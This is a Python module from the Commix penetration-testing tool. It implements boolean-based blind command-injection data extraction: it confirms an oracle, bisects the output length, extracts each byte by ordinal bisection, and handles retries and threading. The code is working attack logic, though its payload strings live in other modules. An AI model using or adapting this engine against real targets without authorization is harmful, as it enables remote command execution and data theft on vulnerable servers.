#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2026 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import threading

from src.utils import settings
from src.utils import progress
from src.core.parse import cmdline as menu
from src.core.controller import checks
from src.core.techniques.boolean_based import bb_injector as injector

try:
  import concurrent.futures
  _THREADS_SUPPORTED = True
except ImportError:
  # "concurrent.futures" needs Python 3.2+; fall back to serial on Python 2.
  _THREADS_SUPPORTED = False

"""
Everything this technique needs to ask a question, kept together so the bisection below reads as the
search it is rather than as an argument list.
"""
class Channel(object):
  def __init__(self, separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter):
    self.separator = separator
    self.prefix = prefix
    self.suffix = suffix
    self.whitespace = whitespace
    self.http_request_method = http_request_method
    self.url = url
    self.vuln_parameter = vuln_parameter

  def ask(self, payload):
    return injector.ask(payload, self.prefix, self.suffix, self.whitespace,
                        self.http_request_method, self.url, self.vuln_parameter)

"""
Whether the target answers a question it was never asked before differently from one it was.

Two questions with known answers, and the page has to tell them apart - otherwise what is being read
is not an answer at all, and everything bisected on it would be noise.
"""
def confirm(channel):
  payloads = checks.boolean_based_payloads()
  holds = channel.ask(payloads.condition_check(channel.separator, holds=True))
  fails = channel.ask(payloads.condition_check(channel.separator, holds=False))
  if holds is None or fails is None:
    return False
  return holds is True and fails is False

"""
One question, asked again once before being given up on - a page that reads as neither true nor
false is more often a transient hiccup, concurrent requests contending for the same target resource
especially, than a real absence of an answer. The same payload both times, not a freshly-built one:
rebuilding it would count as a second step to a caller that renders one dot per step, and this is
still the one step retrying.
"""
def _ask(channel, payload):
  answer = channel.ask(payload)
  if answer is None:
    # A page that reads as neither answer: the byte this question belongs to is asked again by name once
    # it is found, and every byte after it in the run is, too.
    _anomaly.seen = True
    settings.BOOLEAN_JITTER_SEEN = True
    answer = channel.ask(payload)
  return answer

# Whether a page that read as neither answer came back while the byte in hand was being looked for, per thread.
_anomaly = threading.local()

"""
A byte, once found, asked for by name the other way round: is it not this one. A real answer says
no, and a page that is neither answer, or one taken for the wrong one, does not say it reliably - so
where the target has been seen to answer inconsistently, the question is a vote of three, and two
have to agree. The reference confirms a character the same way.
"""
def _validated(channel, cmd, position, value, payloads):
  question = payloads.get_char(channel.separator, cmd, position, value, operator="-ne")
  votes = 3 if settings.BOOLEAN_JITTER_SEEN else 1
  return 2 * sum(1 for _ in range(votes) if channel.ask(question) is False) > votes

# What a halving returns when a question went unanswered - told apart from None, which is a search whose every answer was no.
class _Missed(object):
  def __repr__(self):
    return "MISSED"
  def __bool__(self):
    return False
  __nonzero__ = __bool__

MISSED = _Missed()

def _found(value):
  return value is not None and value is not MISSED

"""
The largest N the answer is still yes for, found by halving rather than by counting.

None where every answer was no, and MISSED where one could not be read at all: the second says
nothing about the value, the first says it sits below the range.
"""
def _bisect(channel, question, low, high):
  found = None
  while low <= high:
    middle = (low + high) // 2
    answer = _ask(channel, question(middle))
    if answer is None:
      return MISSED
    if answer:
      found = middle
      low = middle + 1
    else:
      high = middle - 1
  return found

# What the length search returns when the target said yes to every length asked: no length at all.
_AGREES_TO_ALL = object()

"""
A length, once found, asked for by name the other way round, by a vote of three as a byte is: is the output not this long.
"""
def _length_holds(channel, cmd, length, payloads):
  question = payloads.get_length(channel.separator, cmd, length, operator="-ne")
  return 2 * sum(1 for _ in range(3) if channel.ask(question) is False) > 3

# Said where the length search lost an answer: an empty result after this is not an output of no bytes.
def _length_unread():
  warn_msg = "The length of the output could not be read - the page gave no answer on a second attempt, so what follows is not an empty output."
  settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))

"""
How many bytes the command's output is.

Bracketed by growing a span first, rather than bisecting the whole of '--maxlen' outright: a short output
is then found in about as many questions as its own length takes to double past, not in however many
the ceiling itself would need, and what the search costs reads as the answer's own size instead of a
constant no output's length would ever explain.
"""
def output_length(channel, cmd, ceiling=None, payloads=None):
  ceiling = int(ceiling or settings.MAXLEN)
  payloads = payloads or checks.boolean_based_payloads()
  info_msg = "Retrieving the length of execution output"
  info_msg += "." if settings.VERBOSITY_LEVEL != 0 else ", please wait..."
  settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(info_msg))
  # A dot per question, the way the techniques that wait for their answer mark theirs off.
  def question(candidate):
    asked = payloads.get_length(channel.separator, cmd, candidate, operator="-ge")
    if settings.VERBOSITY_LEVEL == 0:
      settings.print_data_to_stdout(".")
    return asked
  def search():
    low, high = 0, 1
    """
    Nothing caps the growing but implausibility - what this run is willing to read is a limit on the
    reading, and is applied to that below. Capped here instead, the search had an upper bound nothing
    had answered for: an output exactly that long settled one character short of itself.
    """
    sanity = settings.MAX_INFERRED_LENGTH
    while high <= sanity:
      answer = _ask(channel, question(high))
      if answer is None:
        # Neither a yes nor a no - a miss the oracle itself could not settle, not an output of zero length.
        return MISSED
      if not answer:
        break
      low = high
      high *= settings.LENGTH_SEARCH_BASE
    else:
      # Yes all the way up is an oracle agreeing with whatever it is asked, not a very long output.
      return _AGREES_TO_ALL
    return _bisect(channel, question, low, high)
  length = search()
  # Where the target has been seen to answer inconsistently, the length is asked for by name, as every byte is, and searched for again while it does not hold.
  for attempt in range(settings.MAX_REVALIDATION_STEPS * 3 + 1):
    if not settings.BOOLEAN_JITTER_SEEN or not isinstance(length, int) or _length_holds(channel, cmd, length, payloads):
      break
    if attempt == settings.MAX_REVALIDATION_STEPS * 3:
      settings.INCOMPLETE_OUTPUT = True
      warn_msg = "The length of the output did not hold when it was asked for again, on any attempt, so the output is not read: the target is answering inconsistently."
      settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))
      return ""
    if not settings.BOOLEAN_REVALIDATION_SAID:
      settings.BOOLEAN_REVALIDATION_SAID = True
      warn_msg = "The length read back did not hold when it was asked for again, so it is read again: the target is answering inconsistently."
      settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))
    length = search()
  if length is _AGREES_TO_ALL:
    return ""
  if length is MISSED:
    # A question the oracle never answered part-way through, which is not an output of zero length.
    settings.INCOMPLETE_OUTPUT = True
    _length_unread()
    return ""
  if length and length > ceiling:
    settings.INCOMPLETE_OUTPUT = True
    warn_msg = "The output is " + str(length) + " characters long, and this run reads "
    warn_msg += str(ceiling) + " of them. Re-run with a higher '--maxlen' to read the rest of it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    length = ceiling
  if length and settings.VERBOSITY_LEVEL == 0:
    settings.print_data_to_stdout(" (done)")
  if length and length > 1:
    settings.print_data_to_stdout(settings.print_info_msg("Retrieved: " + str(length)))
  return length

"""
Whether this boundary reads a command's output back, asked with one character whose answer is known.

A pipe written with backticks proves execution everywhere and carries the retrieval only on some
sinks, so where it does is found out by asking rather than assumed either way.
"""
def reads_back(channel):
  command, expected = settings.PIPE_RETRIEVAL_PROBE
  return _byte_at(channel, command, 1) == ord(expected)

"""
One byte of the output, found by bisecting its ordinal.

Over whatever pool the run is working with, which '--charset' narrows: a byte known to be one of a
handful of characters sits in a far shorter range than a printable one, and every halving of that
range is a request not sent. The same pool the time-related techniques read, so an answer given
once holds whichever of them ends up asking.
"""
def _byte_at(channel, cmd, position, payloads=None, seen=None):
  payloads = payloads or checks.boolean_based_payloads()
  question = lambda candidate: payloads.get_char(channel.separator, cmd, position, candidate, operator="-le")
  exact = lambda candidate: payloads.get_char(channel.separator, cmd, position, candidate, operator="-eq")
  char_pool = sorted(set(checks.generate_char_pool(position)))
  low, high = char_pool[0], char_pool[-1]

  """
  What the output has already turned out to be made of, asked about before the pool is halved at
  all - the delay-based technique reads its own bytes this way, and this one used to pay the full
  halving for every position however many times the same byte had already come back.

  The set itself is halved, which is a question or two where the pool would have been seven, and the
  answer is the equality question's own - so a guess that was wrong costs those questions and
  nothing else: the halving below still runs, exactly as it did before. Which is also why it is
  asked only of an output whose bytes actually repeat: paid for at every position and collected at
  few, it is slower than the halving it was meant to save.
  """
  if seen is not None:
    narrowed = checks.narrowed_characters(seen)
    if narrowed:
      index = _bisect(channel, lambda position_in_set: question(narrowed[position_in_set]), 0, len(narrowed) - 1)
      if _found(index) and _ask(channel, exact(narrowed[index])):
        return narrowed[index]
  # A pool with nothing missing between its ends is its own range, so it is halved directly rather
  # than by index. The answer is still asked for by name: what the halving cannot tell apart is a
  # byte inside the pool from one above it, and that is true of a pool with no gaps as much as any.
  if high - low + 1 == len(char_pool):
    candidate = _bisect(channel, question, low, high)
    return _confirmed(channel, cmd, position, payloads, candidate, low, high)
  # Otherwise the gaps would be halved away too, which costs more questions than the pool has
  # characters. The members themselves are halved instead - log2 of their number rather than of the
  # span they are spread over - and one more question confirms the character found is the output's
  # own, rather than the nearest one below it that the pool happens to hold.
  index = _bisect(channel, lambda position_in_pool: question(char_pool[position_in_pool]), 0, len(char_pool) - 1)
  if _found(index):
    candidate = char_pool[index]
    if _ask(channel, payloads.get_char(channel.separator, cmd, position, candidate, operator="-eq")):
      return candidate
  # The byte is not one of the pool's members, so it sits in one of the gaps the halving above
  # skipped over. Found the long way rather than given up on: a charset is a statement about what
  # the output is mostly made of, and a character it did not account for is still worth reading.
  candidate = _bisect(channel, question, low, high)
  return _confirmed(channel, cmd, position, payloads, candidate, low, high)

"""
The answer, once it has been asked for by name rather than by range.

The halving asks whether the byte is at least some ordinal, so a byte above everything the pool
holds answers yes to all of them and the search climbs to the pool's own last character - which is
a wrong answer wearing the shape of a right one. Confirming it costs one question, and where it
fails the byte is looked for in the range it can still be: output is mostly ASCII, which is why the
pool stops there, but a byte that is not is worth reading rather than reporting as a '~'.

A byte under the pool's first character is the same answer from the other end: it answers no to
every member, so the halving settles on nothing at all rather than on a character stood in for.
"""
def _confirmed(channel, cmd, position, payloads, candidate, pool_low, pool_high):
  exact = lambda value: payloads.get_char(channel.separator, cmd, position, value, operator="-eq")
  question = lambda value: payloads.get_char(channel.separator, cmd, position, value, operator="-le")
  # A question that went unanswered says nothing about where the byte sits, so no range is widened for it.
  if candidate is MISSED:
    return None
  # Nothing the pool holds was answered yes to, so the byte sits below the first of them.
  if candidate is None:
    if pool_low <= settings.LOWEST_BYTE or not checks.char_pool_expands():
      return None
    below = _bisect(channel, question, settings.LOWEST_BYTE, pool_low - 1)
    if _found(below) and _ask(channel, exact(below)):
      return below
    return None
  if _ask(channel, exact(candidate)):
    return candidate
  # Only the pool's own last character can be standing in for something above it, and only a pool
  # of commix's own is widened to go looking: a byte outside one the user wrote out was not asked for.
  if candidate != pool_high or not checks.char_pool_expands():
    return None
  above = _bisect(channel, question, pool_high + 1, settings.HIGHEST_BYTE)
  if _found(above) and _ask(channel, exact(above)):
    return above
  return None

"""
The command's output, one byte at a time, each found by bisecting its ordinal.

Nothing is waited for and nothing is written anywhere: every byte costs the questions it takes to
halve the range it sits in, which is what makes this the cheapest of the blind channels.

Where the run was given threads, the bytes are read at the same time as one another. Each byte's
own search is a sequence - a half answered before the next is asked - but no byte's search depends
on another's, and nothing here is being timed, so requests that overlap cost the answer nothing.
That is what the time-related techniques cannot do: for them, overlapping requests are the
measurement.
"""
def retrieve(channel, cmd, length=None, payloads=None):
  # One command's own retrieval - the time-related techniques reset the same flag at the same point,
  # for the same reason: a byte this command could not resolve says nothing about the next command,
  # or about a file write or download the oracle carries out afterward, reading the flag unaware it
  # is stale.
  settings.INCOMPLETE_OUTPUT = False
  workers = settings.THREADS if (settings.THREADS > 1 and _THREADS_SUPPORTED) else 1
  # Said before either un-timed phase below spends a request - the length search included, not
  # only the byte-by-byte one - since only there is it still useful advice.
  if workers == 1 and not settings.BOOLEAN_THREADS_SUGGESTED:
    settings.BOOLEAN_THREADS_SUGGESTED = True
    info_msg = "Nothing here is timed, so '--threads' asks for several bytes at once without costing accuracy."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  length = output_length(channel, cmd, payloads=payloads) if length is None else length
  if not length:
    return ""
  positions = list(range(1, length + 1))
  base = "Retrieving the execution output"
  resolved, lock = {}, threading.Lock()
  eta_bar = progress.ProgressBar(maxvalue=length) if menu.options.eta else None
  if eta_bar is None and length > 1:
    settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(base + ": "))

  # Assembled in position order once retrying is done - a position that stayed unresolved is marked
  # rather than dropped, the same way the time-related techniques mark theirs: a silently shorter
  # output is indistinguishable from a real value.
  def _so_far():
    out = ""
    for position in positions:
      ascii_char = resolved.get(position)
      if position not in resolved:
        break
      out += settings.UNRESOLVED_CHAR if ascii_char is None else chr(ascii_char)
    return checks.decoded_byte_output(out)

  # Rendered the way the time-related techniques render theirs, and for the same reasons: a byte not
  # asked for yet is "_", one that could not be read is marked, a character that cannot be shown as
  # itself becomes a space, and only the tail of a long output is kept - a line that is rewritten in
  # place has to stay on one line, which a newline or an overlong output would take it off.
  def _display():
    chars, furthest = [], 0
    for index, position in enumerate(positions, 1):
      if position not in resolved:
        chars.append("_")
        continue
      ascii_char = resolved[position]
      if ascii_char is None:
        chars.append(settings.UNRESOLVED_CHAR)
      else:
        char = chr(ascii_char)
        chars.append(char if char.isprintable() else settings.SINGLE_WHITESPACE)
      furthest = index
    return checks.progress_display_text(chars, furthest, length)

  def _note():
    with lock:
      if eta_bar is not None:
        eta_bar.progress(sum(1 for position in positions if resolved.get(position) is not None))
      else:
        settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(base + ": " + _display()))

  # One memory for the whole output, so a byte read at one position makes the next one cheaper.
  seen = checks.new_observed_characters()
  # Whether the first byte's reading can be put to the test, a command read with payloads of its own aside.
  testable = payloads is None and checks.ordinal_readable_through_od()

  def _reading_changed():
    return checks.ordinal_reading_changed(lambda command, ordinal: _ask(channel, checks.boolean_based_payloads().get_char(channel.separator, command, 1, ordinal, operator="-eq")))

  # Asked beforehand where the bytes are read together, since they are all read the one way.
  if testable and workers > 1:
    _reading_changed()
    testable = False

  def _resolve(position):
    for attempt in range(settings.MAX_REVALIDATION_STEPS * 3 + 1):
      _anomaly.seen = False
      ascii_char = _byte_at(channel, cmd, position, payloads=payloads, seen=seen)
      if testable and position == 1 and not attempt and checks.ordinal_in_doubt(ascii_char) and _reading_changed():
        ascii_char = _byte_at(channel, cmd, position, payloads=payloads, seen=seen)
      if ascii_char is None or not (_anomaly.seen or settings.BOOLEAN_JITTER_SEEN) or \
         _validated(channel, cmd, position, ascii_char, payloads or checks.boolean_based_payloads()):
        break
      settings.BOOLEAN_JITTER_SEEN = True
      if not settings.BOOLEAN_REVALIDATION_SAID:
        settings.BOOLEAN_REVALIDATION_SAID = True
        warn_msg = "A character read back did not hold when it was asked for again, so it is read again: the target is answering inconsistently."
        settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))
    else:
      # Never confirmed, so not printed as though it were: marked as a byte that could not be read.
      ascii_char = None
    resolved[position] = ascii_char
    checks.record_observed_character(seen, ascii_char)
    _note()

  if workers == 1:
    for position in positions:
      _resolve(position)
  else:
    with concurrent.futures.ThreadPoolExecutor(max_workers=min(workers, length)) as executor:
      list(executor.map(_resolve, positions))

  # A position with no answer is usually a transient miss - a lagging response, or one worker's
  # request read as another's - so each one is asked again, alone, whether or not the first pass was
  # threaded. Every position failing is a systematic failure instead, and asking the same oracle
  # twice would only spend the requests again.
  failed_positions = [position for position in positions if resolved.get(position) is None]
  if failed_positions and len(failed_positions) < len(positions):
    info_msg = "Re-attempting " + str(len(failed_positions)) + " character"
    info_msg += "s"[len(failed_positions) == 1:] + " that returned no answer."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    if workers == 1:
      for position in failed_positions:
        _resolve(position)
    else:
      with concurrent.futures.ThreadPoolExecutor(max_workers=min(workers, len(failed_positions))) as executor:
        list(executor.map(_resolve, failed_positions))
    failed_positions = [position for position in failed_positions if resolved.get(position) is None]

  if failed_positions:
    settings.INCOMPLETE_OUTPUT = True
    warn_msg = str(len(failed_positions)) + " of " + str(len(positions)) + " character"
    warn_msg += "s"[len(positions) == 1:] + " could not be extracted (no answer was ever read for "
    warn_msg += ("them" if len(failed_positions) != 1 else "it") + ", on a second attempt either) - "
    warn_msg += ("they are" if len(failed_positions) != 1 else "it is") + " marked '"
    warn_msg += settings.UNRESOLVED_CHAR + "' in the retrieved output below."
    if menu.options.charset:
      # Said here rather than left to be guessed at: a character the given charset leaves out cannot
      # be found however many times it is asked for, and reads exactly like an oracle that misfired.
      warn_msg += " The run was given '--charset', and a character the output holds but that set"
      warn_msg += " leaves out is never found - which is what this looks like."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

  output = _so_far()
  if settings.VERBOSITY_LEVEL == 0:
    settings.close_progress_line()
  return output

"""
The exploitation function.
(call the injection handler)
"""
def exploitation(url, timesec, filename, http_request_method, injection_type, technique):
  from src.core.controller import handler
  return handler.do_boolean_based_process(url, timesec, filename, http_request_method, injection_type, technique)

# eof
